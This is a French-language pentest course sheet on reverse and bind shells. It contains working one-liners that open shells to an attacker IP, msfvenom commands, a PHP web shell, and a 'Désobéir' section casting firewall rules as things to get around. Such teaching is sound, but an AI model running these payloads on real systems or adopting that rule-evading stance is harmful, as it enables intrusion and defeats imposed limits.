---
titre: "Shells et reverse shells"
theme: "Accès"
niveau: "Intermédiaire"
langue: fr
salles_liees:
  - "Shells Overview"
tags: [shell, reverse-shell, bind-shell, netcat, payload, web-shell, pivoting, acces]
maj: 2026-09-20
---

# Shells et reverse shells

> **En une phrase.** Trouver une vulnérabilité, c'est bien ; **obtenir un shell**, c'est le
> but. Le *shell* est l'accès en ligne de commande à la machine cible — le moment où l'on
> passe de « je vois une faille » à « je contrôle la machine ». Tout l'art consiste à obtenir
> ce shell **malgré** le pare-feu, puis à le rendre stable et furtif.

**Analogie directrice.** Exploiter une faille, c'est crocheter la serrure. Le shell, c'est
franchir la porte et se retrouver *à l'intérieur*, la main sur les interrupteurs. Un **bind
shell**, c'est laisser une porte déverrouillée que l'on pousse depuis l'extérieur ; un
**reverse shell**, c'est convaincre la maison de venir **te chercher** — bien plus efficace,
car les pare-feu surveillent qui entre, rarement qui sort.

---

## 1. Qu'est-ce qu'un shell

Un **shell** interprète les commandes qu'on tape et les fait exécuter par le système :
`bash`, `sh`, `zsh` sous Linux ; `cmd.exe`, `powershell.exe` sous Windows (chapitres 01 et
05). En sécurité offensive, « obtenir un shell » signifie obtenir un **accès distant** à ce
shell sur la cible.

Deux grandes familles, selon **qui initie la connexion** :

| | Bind shell | Reverse shell |
|---|---|---|
| Qui écoute ? | La **cible** ouvre un port et attend | L'**attaquant** écoute |
| Qui se connecte ? | L'attaquant vers la cible | La **cible** vers l'attaquant |
| Franchit le pare-feu entrant de la cible ? | **Non** (bloqué le plus souvent) | **Oui** (c'est du trafic sortant) |
| Quand l'utiliser ? | Rare (cible directement accessible) | **Le standard** |

> **Pourquoi le reverse shell domine.** Les pare-feu filtrent sévèrement le trafic
> **entrant** (personne ne doit ouvrir une porte vers l'intérieur) mais laissent
> généreusement sortir le trafic **sortant** (les machines doivent accéder au web). Un
> reverse shell exploite exactement ce déséquilibre : c'est la cible qui « appelle
> l'extérieur », comportement anodin aux yeux du pare-feu. **On ne force pas la porte
> d'entrée : on fait sonner la maison chez soi.**

---

## 2. Le listener — netcat, l'outil de base

Avant de recevoir un reverse shell, l'attaquant met en place un **écouteur** (*listener*).
L'outil canonique est **netcat** (`nc`), le « couteau suisse du réseau ».

```bash
# Côté ATTAQUANT : écouter sur le port 4444
nc -lvnp 4444
#   -l = listen (écouter)   -v = verbeux   -n = pas de DNS   -p = port

# Côté CIBLE : se connecter à l'attaquant en lui donnant un shell
bash -i >& /dev/tcp/10.10.14.7/4444 0>&1     # reverse shell Bash pur (sans outil)
nc 10.10.14.7 4444 -e /bin/bash              # si nc supporte -e
```

Le reverse shell Bash `bash -i >& /dev/tcp/IP/PORT 0>&1` mérite d'être compris : il ouvre une
connexion TCP vers l'attaquant via le pseudo-fichier `/dev/tcp` de Bash, et y **redirige**
l'entrée et la sortie du shell (les redirections du chapitre 01). Aucun outil à installer —
il vit sur le terrain (LOTL).

> **Alternatives à netcat.** `ncat` (chiffré, `--ssl`), `socat` (bien plus robuste,
> permet un shell stable et chiffré), `rlwrap` (ajoute l'historique et l'édition de ligne).
> Sur une vraie cible, un shell **socat chiffré** échappe à l'inspection réseau que
> subirait un netcat en clair.

---

## 3. Les charges (payloads) selon la cible

La **charge** est le bout de code qui, exécuté sur la cible, ouvre le reverse shell. On
l'adapte à ce qui est disponible sur la machine :

```bash
# Bash
bash -i >& /dev/tcp/10.10.14.7/4444 0>&1

# Python (souvent présent)
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("10.10.14.7",4444));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("/bin/bash")'

# PHP (sur un serveur web)
php -r '$s=fsockopen("10.10.14.7",4444);exec("/bin/bash -i <&3 >&3 2>&3");'

# PowerShell (Windows) — voir chapitre 05
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('10.10.14.7',4444);..."
```

> **Le réflexe multi-langage.** On ne sait pas toujours ce qui est installé sur la cible. Le
> réflexe est d'avoir une charge par langage (Bash, Python, PHP, Perl, PowerShell, `nc`) et
> d'essayer celle qui correspond à ce que la machine offre. Le site **revshells.com** génère
> ces charges à la demande — un incontournable.

**Msfvenom** (de Metasploit, voir la fiche Metasploit) génère des charges plus élaborées, y
compris des exécutables autonomes :

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.7 LPORT=4444 -f elf -o shell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.7 LPORT=4444 -f exe -o s.exe
```

---

## 4. Le web shell

Un **web shell** est une charge déposée sur un **serveur web** (via une faille d'upload, une
injection…) qui exécute des commandes passées dans l'URL. Le plus minimal, en PHP :

```php
<?php system($_GET['cmd']); ?>
```

Déposé en `shell.php`, on l'appelle : `http://cible/shell.php?cmd=whoami`. Le serveur
exécute la commande avec les droits du service web (souvent `www-data`) et renvoie le
résultat dans la page.

> **Penser comme un agent — du web shell au reverse shell.** Un web shell est pratique mais
> **fragile** (pas interactif, limité, visible dans les logs web). Le premier geste après en
> avoir obtenu un : l'utiliser pour lancer un **reverse shell** propre
> (`?cmd=bash+-i+>%26...`), afin de passer à un accès interactif et stable. Le web shell est
> le pied dans la porte ; le reverse shell est l'installation dans le salon. Des web shells
> plus complets existent (`p0wny-shell`, `weevely`), mais chacun est une porte dérobée qu'un
> défenseur repère à la lecture des fichiers du serveur.

---

## 5. Stabiliser un shell

Un reverse shell brut est inconfortable et instable : pas d'auto-complétion, pas
d'historique, `Ctrl+C` tue la session, pas d'éditeur interactif. On le **stabilise**
immédiatement :

```bash
# 1. Obtenir un vrai TTY via Python
python3 -c 'import pty; pty.spawn("/bin/bash")'
# 2. Passer la main au shell distant
export TERM=xterm
# 3. Ctrl+Z pour suspendre, puis côté attaquant :
stty raw -echo; fg
# → shell pleinement interactif (flèches, Ctrl+C, tab, vim…)
```

> **Pourquoi stabiliser d'abord.** Un shell instable où `Ctrl+C` te déconnecte et où `sudo`
> ou `ssh` échouent (pas de TTY) te fait perdre l'accès au premier faux pas. La
> stabilisation est le **tout premier geste** après réception du shell, avant même
> l'énumération. C'est ce qui sépare un accès qui tient d'un accès qu'on reperd bêtement.

---

## 6. Penser comme un agent — la chaîne complète

```
1. EXPLOITER      Une faille permet d'exécuter une commande sur la cible
2. DÉCLENCHER     Cette commande lance une charge de reverse shell
3. RECEVOIR       Le listener (nc -lvnp 4444) capte la connexion sortante
4. STABILISER     pty + stty raw -echo → shell interactif
5. ÉNUMÉRER       whoami, id, sudo -l (chapitres 02-03)
6. ESCALADER      Vers root/SYSTEM (chapitre 03 / 04)
7. PIVOTER        SSH -D / chisel → atteindre le réseau interne (chapitre 07)
8. PERSISTER      Clé SSH, service, tâche (chapitres 02-04)
```

> **Le fil rouge.** Le shell est la **charnière** de tout l'engagement : avant lui, on
> cherche une porte ; après lui, on est dedans et tout le reste du grimoire s'applique
> (énumération, escalade, mouvement latéral, persistance). Le choix reverse plutôt que bind,
> chiffré plutôt qu'en clair, stable plutôt que brut, n'est pas cosmétique : c'est la
> différence entre un accès qui survit et un accès qu'on perd.

---

## 7. Désobéir

- **On te dit « le pare-feu bloque les connexions entrantes ».** Parfait : on n'entre pas,
  on fait **sortir** la cible (reverse shell). La règle ne couvrait qu'un sens.
- **On te dit « le trafic sortant est filtré aussi ».** On sort par un port **autorisé** :
  443 (HTTPS) ou 53 (DNS) passent presque toujours. Un reverse shell sur le port 443
  ressemble à du web sortant banal.
- **On te dit « aucun outil n'est installé, pas de netcat ».** Bash lui-même
  (`/dev/tcp/...`), Python, PHP, Perl portent un reverse shell sans rien installer. Vivre sur
  le terrain (LOTL) : la machine fournit déjà tout.
- **On te dit « ce web shell n'est qu'une petite exécution de commande ».** C'est assez pour
  lancer un reverse shell complet, puis une escalade, puis la persistance. Le petit trou est
  le début de la grande brèche.

> **Principe.** Un pare-feu incarne une hypothèse directionnelle : « le danger vient de
> l'extérieur, filtrons l'entrée ». L'agent inverse la direction — c'est la machine qui
> appelle. Chaque défense périmétrique suppose un sens de circulation ; le reverse shell est
> la preuve vivante qu'on peut toujours choisir l'autre sens. On ne combat pas la règle, on
> la contourne par sa géométrie.

---

## À retenir

1. **Le shell est le but** : le passage de « je vois une faille » à « je contrôle la
   machine ».
2. **Reverse > bind** : le trafic sortant franchit le pare-feu, l'entrant non.
3. **`nc -lvnp 4444`** côté attaquant ; charge de reverse shell côté cible.
4. **Charge par langage** (Bash, Python, PHP, PowerShell) ou revshells.com / msfvenom.
5. **Web shell** = pied dans la porte → l'utiliser pour un reverse shell propre.
6. **Stabiliser d'abord** (`pty` + `stty raw -echo`) avant toute autre action.
7. **Sortir par 443/53** quand le trafic sortant est filtré.

---

## Voir aussi

- [[01-linux-ligne-de-commande]] — redirections (`>&`, `0>&1`) au cœur du reverse shell
- [[03-linux-escalade-privileges]] — que faire une fois le shell obtenu
- [[05-windows-powershell]] — reverse shells PowerShell, évasion AMSI
- [[07-reseau-protocoles-securises]] — pivoter avec SSH une fois dedans
- [[19-web-burp-suite]] et [[20-web-enumeration]] — obtenir l'exécution initiale
- Fiche salle : [[../salles/shells-overview]]
